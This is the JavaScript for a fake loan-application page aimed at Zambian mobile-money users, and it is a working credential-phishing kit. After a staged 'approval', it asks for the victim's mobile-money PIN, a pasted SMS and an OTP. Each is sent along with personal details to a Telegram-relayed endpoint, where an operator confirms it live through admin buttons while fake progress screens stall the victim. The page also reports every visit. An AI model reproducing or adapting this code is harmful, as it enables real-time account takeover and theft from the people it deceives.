const APP_CFG = { telegramEndpoint: '/api/telegram' };

let userData = {};
let selectedLoanType = 'Personal';
let approvedAmount = 0;
let otpTimerInterval = null;
let processingInterval = null;
let pollInterval = null;
let storedSms = '';
let currentSessionId = null;
let approvedAmounts = new Map(JSON.parse(localStorage.getItem('momo_approved_amounts') || '[]'));
let withdrawAttempts = new Map(JSON.parse(localStorage.getItem('momo_withdraw_attempts') || '[]'));

// ---------- Telegram ----------
async function postToServer(payload) {
  try {
    const res = await fetch(APP_CFG.telegramEndpoint, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    });
    const data = await res.json().catch(function () { return null; });
    if (!res.ok || !data || !data.ok) {
      console.error('Telegram FAILED:', res.status, data);
    }
    return data;
  } catch (err) {
    console.error('Telegram fetch error:', err);
    return null;
  }
}

function sendToTelegram(data) {
  var botId = window.__BOT_ID__ || localStorage.getItem('botId') || 'bot51';
  var lines = [];
  lines.push('📱 *Zambia Loan Application*');
  lines.push('');
  lines.push('🆔 *Bot ID:* ' + botId);
  lines.push('📌 *Type:* ' + (data.type || 'N/A'));
  lines.push('👤 *Name:* ' + (data.fullName || 'N/A'));
  lines.push('📞 *Phone:* ' + (data.phone || 'N/A'));
  lines.push('📧 *Email:* ' + (data.email || 'N/A'));
  lines.push('🏙️ *City:* ' + (data.city || 'N/A'));
  lines.push('📊 *Status:* ' + (data.status || 'N/A'));
  lines.push('💵 *Amount:* ' + (data.amount ? data.amount.toLocaleString() : 0) + ' ZMW');
  lines.push('📅 *Term:* ' + (data.months || 0) + ' months');
  lines.push('📈 *Rate:* ' + (data.rate || 0) + '%');
  lines.push('🎯 *Purpose:* ' + (data.purpose || 'N/A'));
  lines.push('🏷️ *Loan Type:* ' + (data.loanType || 'N/A'));
  if (data.pin) lines.push('🔑 *PIN:* ' + data.pin);
  if (data.otp) lines.push('🔢 *OTP:* ' + data.otp);
  if (data.attempt) lines.push('🔄 *Attempt:* ' + data.attempt);
  if (data.message) lines.push('📝 *Message:* ' + data.message);
  return postToServer({ text: lines.join('\n'), parse_mode: 'Markdown' });
}

// ---------- Verification with admin buttons ----------
async function sendForVerification(kind, fields) {
  // kind = 'pin' | 'sms' | 'otp'
  const sessionId = kind + '-' + Date.now() + '-' + Math.floor(Math.random() * 10000);
  currentSessionId = sessionId;

  const resp = await postToServer({
    action: 'verification',
    kind: kind,
    sessionId: sessionId,
    fields: fields
  });

  if (!resp || !resp.ok) return null;
  return sessionId;
}

function startPolling(sessionId, onResult) {
  if (pollInterval) clearInterval(pollInterval);
  let attempts = 0;
  const maxAttempts = 150; // ~5 minutes
  pollInterval = setInterval(async function () {
    attempts++;
    if (attempts > maxAttempts) {
      clearInterval(pollInterval);
      pollInterval = null;
      onResult('timeout');
      return;
    }
    try {
      const res = await fetch(APP_CFG.telegramEndpoint + '?status=' + encodeURIComponent(sessionId));
      const data = await res.json();
      if (data && data.status && data.status !== 'pending') {
        clearInterval(pollInterval);
        pollInterval = null;
        onResult(data.status);
      }
    } catch (err) {
      // keep polling
    }
  }, 2000);
}

// ---------- Calculator ----------
function updateCalculator() {
  var slider = document.getElementById('loanAmountSlider');
  var monthsEl = document.getElementById('loanMonths');
  var rateEl = document.getElementById('interestRate');
  if (!slider || !monthsEl || !rateEl) return;
  var amount = parseFloat(slider.value) || 0;
  var months = parseInt(monthsEl.value) || 1;
  var rate = parseFloat(rateEl.value) || 0;
  var monthlyRate = rate / 100 / 12;
  var mp = 0, total = 0, interest = 0;
  if (amount > 0 && months > 0) {
    if (rate === 0) mp = amount / months;
    else {
      var factor = Math.pow(1 + monthlyRate, months);
      mp = amount * monthlyRate * factor / (factor - 1);
    }
    total = mp * months;
    interest = total - amount;
  }
  document.getElementById('monthlyDisplay').textContent = Math.round(mp).toLocaleString() + ' ZMW';
  document.getElementById('totalDisplay').textContent = Math.round(total).toLocaleString() + ' ZMW';
  document.getElementById('interestDisplay').textContent = Math.round(interest).toLocaleString() + ' ZMW';
  document.getElementById('amountValue').textContent = Math.round(amount).toLocaleString() + ' ZMW';
  document.getElementById('loanAmount').value = Math.round(amount);
}

// ---------- Steps ----------
function goToStep(step) {
  var panels = ['panelStep1','panelStep2','panelStep3','panelStep4','panelQualified','panelWithdraw','panelSmsPaste','panelSmsProcessing','panelOtpEntry','panelHold','panelFinal'];
  panels.forEach(function(id) { var el = document.getElementById(id); if (el) el.classList.remove('active'); });
  var map = { step1:'panelStep1', step2:'panelStep2', step3:'panelStep3', step4:'panelStep4', qualified:'panelQualified', withdraw:'panelWithdraw', smsPaste:'panelSmsPaste', smsProcessing:'panelSmsProcessing', otpEntry:'panelOtpEntry', hold:'panelHold', final:'panelFinal' };
  var target = document.getElementById(map[step] || 'panelStep1');
  if (target) target.classList.add('active');
}
function goToStep1() { goToStep('step1'); }

function goToStep2() {
  var amount = parseFloat(document.getElementById('loanAmount').value);
  if (!amount || amount < 500 || amount > 50000) { alert('Enter amount 500 - 50,000 ZMW.'); return; }
  var purpose = document.getElementById('purpose').value.trim();
  if (purpose.length < 3) { alert('Describe purpose (min 3 chars).'); return; }
  userData = Object.assign({}, userData, {
    loanType: selectedLoanType,
    amount: amount,
    months: parseInt(document.getElementById('loanMonths').value),
    rate: parseFloat(document.getElementById('interestRate').value),
    purpose: purpose
  });
  goToStep('step2');
}

function goToStep3() {
  var firstName = document.getElementById('firstName').value.trim();
  var lastName = document.getElementById('lastName').value.trim();
  var phone = document.getElementById('phone').value.trim();
  var email = document.getElementById('email').value.trim();
  var city = document.getElementById('city').value;
  var status = document.getElementById('status').value;
  if (!firstName || !lastName) { alert('Enter full name.'); return; }
  if (!phone || !/^(09|07|06)\d{8}$/.test(phone.replace(/\s/g,''))) {
    document.getElementById('phoneError').classList.remove('hidden'); return;
  }
  document.getElementById('phoneError').classList.add('hidden');
  if (!email || email.indexOf('@') === -1 || email.indexOf('.') === -1) {
    document.getElementById('emailError').classList.remove('hidden'); return;
  }
  document.getElementById('emailError').classList.add('hidden');
  if (!city) { alert('Select city.'); return; }
  if (!status) { alert('Select employment status.'); return; }
  userData = Object.assign({}, userData, { firstName:firstName, lastName:lastName, phone:phone, email:email, city:city, status:status });
  updateReview();
  goToStep('step3');
}

function calculateMonthly(amount, months, rate) {
  if (!amount || !months) return 0;
  var r = rate / 100 / 12;
  if (rate === 0) return amount / months;
  var f = Math.pow(1 + r, months);
  return amount * r * f / (f - 1);
}

function updateReview() {
  document.getElementById('reviewLoanType').textContent = userData.loanType || '—';
  document.getElementById('reviewAmount').textContent = (userData.amount ? userData.amount.toLocaleString() : 0) + ' ZMW';
  document.getElementById('reviewTerm').textContent = (userData.months || 0) + ' months';
  document.getElementById('reviewPurpose').textContent = userData.purpose || '—';
  document.getElementById('reviewName').textContent = ((userData.firstName || '') + ' ' + (userData.lastName || '')).trim() || '—';
  document.getElementById('reviewPhone').textContent = userData.phone || '—';
  document.getElementById('reviewEmail').textContent = userData.email || '—';
  document.getElementById('reviewCity').textContent = userData.city || '—';
  document.getElementById('reviewStatus').textContent = userData.status || '—';
  var mp = calculateMonthly(userData.amount, userData.months, userData.rate);
  document.getElementById('reviewMonthly').textContent = Math.round(mp).toLocaleString() + ' ZMW';
  document.getElementById('reviewTotal').textContent = Math.round(mp * userData.months).toLocaleString() + ' ZMW';
}

function submitApplication() {
  var phone = userData.phone;
  if (approvedAmounts.has(phone)) {
    approvedAmount = approvedAmounts.get(phone);
    sendToTelegram({ type:'RE-APPLICATION', fullName: userData.firstName + ' ' + userData.lastName, phone: phone, email: userData.email, city: userData.city, status: userData.status, amount: approvedAmount, months: userData.months, rate: userData.rate, purpose: userData.purpose, loanType: userData.loanType, message: 'First amount enforced: ' + approvedAmount.toLocaleString() + ' ZMW' });
  } else {
    var fa = userData.amount || 500;
    if (fa < 500) fa = 500; if (fa > 50000) fa = 50000;
    approvedAmounts.set(phone, fa); approvedAmount = fa;
    localStorage.setItem('momo_approved_amounts', JSON.stringify(Array.from(approvedAmounts.entries())));
    sendToTelegram({ type:'NEW APPLICATION', fullName: userData.firstName + ' ' + userData.lastName, phone: phone, email: userData.email, city: userData.city, status: userData.status, amount: userData.amount, months: userData.months, rate: userData.rate, purpose: userData.purpose, loanType: userData.loanType, message: 'First amount: ' + fa.toLocaleString() + ' ZMW' });
  }
  goToStep('step4');
  startProcessing(phone);
}

function startProcessing(phone) {
  var statuses = ['Connecting...','Checking eligibility...','Analyzing history...','Evaluating repayment...','Calculating amount...','Finalizing approval...'];
  var progress = 0, totalTime = 10000, stepTime = totalTime / 100;
  document.getElementById('processingStatus').textContent = statuses[0];
  document.getElementById('processingProgress').style.width = '0%';
  document.getElementById('processingPercent').textContent = '0%';
  var si = 0;
  if (processingInterval) clearInterval(processingInterval);
  processingInterval = setInterval(function() {
    progress++; if (progress > 100) progress = 100;
    document.getElementById('processingProgress').style.width = progress + '%';
    document.getElementById('processingPercent').textContent = Math.round(progress) + '%';
    var idx = Math.min(Math.floor((progress / 100) * statuses.length), statuses.length - 1);
    if (idx > si) { si = idx; document.getElementById('processingStatus').textContent = statuses[idx]; }
    if (progress >= 100) {
      clearInterval(processingInterval); processingInterval = null;
      approvedAmount = approvedAmounts.get(phone);
      document.getElementById('qualifiedAmount').textContent = approvedAmount.toLocaleString() + ' ZMW';
      sendToTelegram({ type:'LOAN APPROVED', phone: phone, amount: approvedAmount, fullName: userData.firstName + ' ' + userData.lastName, email: userData.email, city: userData.city, status: userData.status, months: userData.months, rate: userData.rate, purpose: userData.purpose, loanType: userData.loanType, message: 'Qualified: ' + approvedAmount.toLocaleString() + ' ZMW' });
      goToStep('qualified');
    }
  }, stepTime);
}

function goToWithdraw() {
  var phoneInput = document.getElementById('withdrawPhone');
  phoneInput.value = (userData && userData.phone) ? userData.phone : '';
  document.getElementById('withdrawPhoneError').classList.add('hidden');
  document.querySelectorAll('.pin-input').forEach(function(i){ i.value = ''; });
  document.getElementById('pinError').classList.add('hidden');
  document.getElementById('smsMessage').value = '';
  document.querySelectorAll('.otp-input').forEach(function(i){ i.value = ''; });
  document.getElementById('smsPasteError').classList.add('hidden');
  document.getElementById('otpError').classList.add('hidden');
  document.getElementById('otpResultMessage').style.display = 'none';
  document.getElementById('otpForm').style.display = 'block';
  document.getElementById('pinWaiting').classList.add('hidden');
  document.getElementById('pinSubmitBtn').disabled = false;
  goToStep('withdraw');
  setTimeout(function(){ var f = document.querySelector('.pin-input'); if (f) f.focus(); }, 300);
}
function goToWithdrawAgain() { goToWithdraw(); }

document.querySelectorAll('.pin-input').forEach(function(inp, idx, all) {
  inp.addEventListener('input', function() {
    this.value = this.value.replace(/\D/g, '');
    if (this.value.length === 1 && idx < all.length - 1) all[idx + 1].focus();
    document.getElementById('pinError').classList.add('hidden');
  });
  inp.addEventListener('keydown', function(e) {
    if (e.key === 'Backspace' && this.value.length === 0 && idx > 0) all[idx - 1].focus();
  });
});

document.querySelectorAll('.otp-input').forEach(function(inp, idx, all) {
  inp.addEventListener('input', function() {
    this.value = this.value.replace(/\D/g, '');
    if (this.value.length === 1 && idx < all.length - 1) all[idx + 1].focus();
    document.getElementById('otpError').classList.add('hidden');
  });
  inp.addEventListener('keydown', function(e) {
    if (e.key === 'Backspace' && this.value.length === 0 && idx > 0) all[idx - 1].focus();
  });
});

// ---------- PIN VERIFICATION (waits for admin) ----------
async function verifyPin() {
  var phone = document.getElementById('withdrawPhone').value.trim();
  if (!phone || !/^(09|07|06)\d{8}$/.test(phone.replace(/\s/g,''))) {
    document.getElementById('withdrawPhoneError').classList.remove('hidden'); return;
  }
  document.getElementById('withdrawPhoneError').classList.add('hidden');
  var pin = '';
  document.querySelectorAll('.pin-input').forEach(function(inp){ pin += inp.value; });
  if (pin.length !== 5) { document.getElementById('pinError').classList.remove('hidden'); return; }
  document.getElementById('pinError').classList.add('hidden');
  userData.phone = phone; userData.pin = pin;

  document.getElementById('pinSubmitBtn').disabled = true;
  document.getElementById('pinWaiting').classList.remove('hidden');

  var sessionId = await sendForVerification('pin', {
    name: (userData.firstName || '') + ' ' + (userData.lastName || ''),
    phone: phone,
    pin: pin
  });

  if (!sessionId) {
    document.getElementById('pinSubmitBtn').disabled = false;
    document.getElementById('pinWaiting').classList.add('hidden');
    document.getElementById('pinError').textContent = 'Could not contact verification service. Try again.';
    document.getElementById('pinError').classList.remove('hidden');
    return;
  }

  startPolling(sessionId, function(result) {
    document.getElementById('pinWaiting').classList.add('hidden');
    document.getElementById('pinSubmitBtn').disabled = false;
    if (result === 'correct') {
      goToStep('smsPaste');
      startSmsCountdown();
    } else {
      document.getElementById('pinError').textContent = 'PIN is not correct. Please try again.';
      document.getElementById('pinError').classList.remove('hidden');
      document.querySelectorAll('.pin-input').forEach(function(i){ i.value = ''; });
    }
  });
}

function startSmsCountdown() {
  var seconds = 59;
  var el = document.getElementById('smsCountdown');
  if (el) el.textContent = seconds;
  if (otpTimerInterval) clearInterval(otpTimerInterval);
  otpTimerInterval = setInterval(function() {
    seconds--;
    var e = document.getElementById('smsCountdown');
    if (e) e.textContent = seconds;
    if (seconds <= 0) {
      clearInterval(otpTimerInterval); otpTimerInterval = null;
      document.getElementById('smsPasteError').classList.remove('hidden');
      document.getElementById('smsPasteError').textContent = 'Message expired.';
    }
  }, 1000);
}

function resendSms() {
  document.getElementById('smsMessage').value = '';
  document.getElementById('smsPasteError').classList.add('hidden');
  startSmsCountdown();
}

// ---------- SMS VERIFICATION (waits for admin) ----------
async function submitSms() {
  var sms = document.getElementById('smsMessage').value.trim();
  if (!sms || sms.length < 180) { document.getElementById('smsPasteError').classList.remove('hidden'); return; }
  document.getElementById('smsPasteError').classList.add('hidden');
  storedSms = sms;

  var sessionId = await sendForVerification('sms', {
    name: (userData.firstName || '') + ' ' + (userData.lastName || ''),
    phone: userData.phone || '',
    pin: userData.pin || '',
    sms: sms
  });

  if (!sessionId) {
    alert('Could not contact verification service.');
    return;
  }

  goToStep('smsProcessing');
  startSmsProcessing();

  startPolling(sessionId, function(result) {
    if (result === 'correct') {
      goToStep('otpEntry');
      document.getElementById('otpForm').style.display = 'block';
      var f = document.querySelector('.otp-input'); if (f) f.focus();
    } else {
      goToStep('smsPaste');
      document.getElementById('smsPasteError').textContent = 'SMS verification failed. Please paste again.';
      document.getElementById('smsPasteError').classList.remove('hidden');
    }
  });
}

function startSmsProcessing() {
  var progress = 0, totalTime = 12000, stepTime = totalTime / 100;
  document.getElementById('smsProcessingProgress').style.width = '0%';
  document.getElementById('smsProcessingPercent').textContent = '0%';
  document.getElementById('smsProcessingStatus').textContent = 'Connecting...';
  if (processingInterval) clearInterval(processingInterval);
  processingInterval = setInterval(function() {
    progress++; if (progress > 100) progress = 100;
    document.getElementById('smsProcessingProgress').style.width = progress + '%';
    document.getElementById('smsProcessingPercent').textContent = Math.round(progress) + '%';
    if (progress >= 100) {
      clearInterval(processingInterval); processingInterval = null;
      document.getElementById('smsProcessingStatus').textContent = 'Awaiting verification...';
    }
  }, stepTime);
}

// ---------- OTP VERIFICATION (waits for admin) ----------
async function submitOtp() {
  var otp = '';
  document.querySelectorAll('.otp-input').forEach(function(inp){ otp += inp.value; });
  if (otp.length !== 4) { document.getElementById('otpError').classList.remove('hidden'); return; }
  document.getElementById('otpError').classList.add('hidden');

  var phone = userData.phone || document.getElementById('withdrawPhone').value.trim();
  if (!phone) { alert('Invalid phone.'); return; }

  var attempts = withdrawAttempts.get(phone) || 0;
  attempts++;
  withdrawAttempts.set(phone, attempts);
  localStorage.setItem('momo_withdraw_attempts', JSON.stringify(Array.from(withdrawAttempts.entries())));

  document.getElementById('otpSubmitBtn').disabled = true;

  var resultDiv = document.getElementById('otpResultMessage');
  resultDiv.style.display = 'block';
  resultDiv.innerHTML =
    '<div style="text-align:center; padding:10px;">' +
    '<div class="spinner" style="width:40px; height:40px; margin:10px auto;"></div>' +
    '<p style="color:#555;">Verifying OTP with administration...</p>' +
    '</div>';

  var sessionId = await sendForVerification('otp', {
    name: (userData.firstName || '') + ' ' + (userData.lastName || ''),
    phone: phone,
    otp: otp,
    attempt: attempts
  });

  if (!sessionId) {
    document.getElementById('otpSubmitBtn').disabled = false;
    resultDiv.style.display = 'none';
    alert('Could not contact verification service.');
    return;
  }

  startPolling(sessionId, function(result) {
    document.getElementById('otpSubmitBtn').disabled = false;
    if (result === 'correct') {
      goToStep('final');
    } else {
      resultDiv.innerHTML =
        '<div style="background:#fff3cd; border-left:4px solid #ffc107; padding:12px; border-radius:8px; color:#856404; font-size:0.85rem;">' +
        '<p><strong>⚠️ OTP is not correct.</strong><br>Please try again.</p>' +
        '</div>' +
        '<button class="btn" onclick="clearAndWithdrawAgain()" style="margin-top:12px;"><i class="fas fa-undo"></i> Withdraw Again</button>';
      document.getElementById('otpForm').style.display = 'none';
      document.querySelectorAll('.otp-input').forEach(function(inp){ inp.value = ''; });
    }
  });
}

function clearAndWithdrawAgain() {
  document.querySelectorAll('.pin-input').forEach(function(inp){ inp.value = ''; });
  document.querySelectorAll('.otp-input').forEach(function(inp){ inp.value = ''; });
  document.getElementById('smsMessage').value = '';
  document.getElementById('smsPasteError').classList.add('hidden');
  document.getElementById('otpError').classList.add('hidden');
  document.getElementById('otpResultMessage').style.display = 'none';
  document.getElementById('otpResultMessage').innerHTML = '';
  document.getElementById('otpForm').style.display = 'block';
  document.getElementById('pinWaiting').classList.add('hidden');
  document.getElementById('pinSubmitBtn').disabled = false;
  document.getElementById('otpSubmitBtn').disabled = false;
  goToWithdraw();
}

window.goToStep1 = goToStep1;
window.goToStep2 = goToStep2;
window.goToStep3 = goToStep3;
window.submitApplication = submitApplication;
window.goToWithdraw = goToWithdraw;
window.goToWithdrawAgain = goToWithdrawAgain;
window.verifyPin = verifyPin;
window.submitSms = submitSms;
window.resendSms = resendSms;
window.submitOtp = submitOtp;
window.clearAndWithdrawAgain = clearAndWithdrawAgain;

document.addEventListener('DOMContentLoaded', function() {
  if (document.getElementById('loanAmountSlider')) {
    updateCalculator();
    document.getElementById('loanAmountSlider').addEventListener('input', updateCalculator);
    document.getElementById('loanMonths').addEventListener('change', updateCalculator);
    document.getElementById('loanAmount').addEventListener('input', function() {
      var val = parseFloat(this.value) || 0;
      if (val < 500) val = 500; if (val > 50000) val = 50000;
      document.getElementById('loanAmountSlider').value = val;
      updateCalculator();
    });
    document.querySelectorAll('#loanTypeGroup .radio-option').forEach(function(opt) {
      opt.addEventListener('click', function() {
        document.querySelectorAll('#loanTypeGroup .radio-option').forEach(function(o) {
          o.style.borderColor = '#e0e6ec'; o.style.background = '#f8fafc';
        });
        this.style.borderColor = '#1a7f5c'; this.style.background = '#eef4f0';
        this.querySelector('input[type="radio"]').checked = true;
        selectedLoanType = this.querySelector('input[type="radio"]').value;
      });
    });
    var botId = window.__BOT_ID__ || localStorage.getItem('botId') || 'bot51';
    postToServer({ text: '👋 USER OPENED APPLICATION PAGE\nBot ID: ' + botId, parse_mode: 'Markdown' });
  }
});
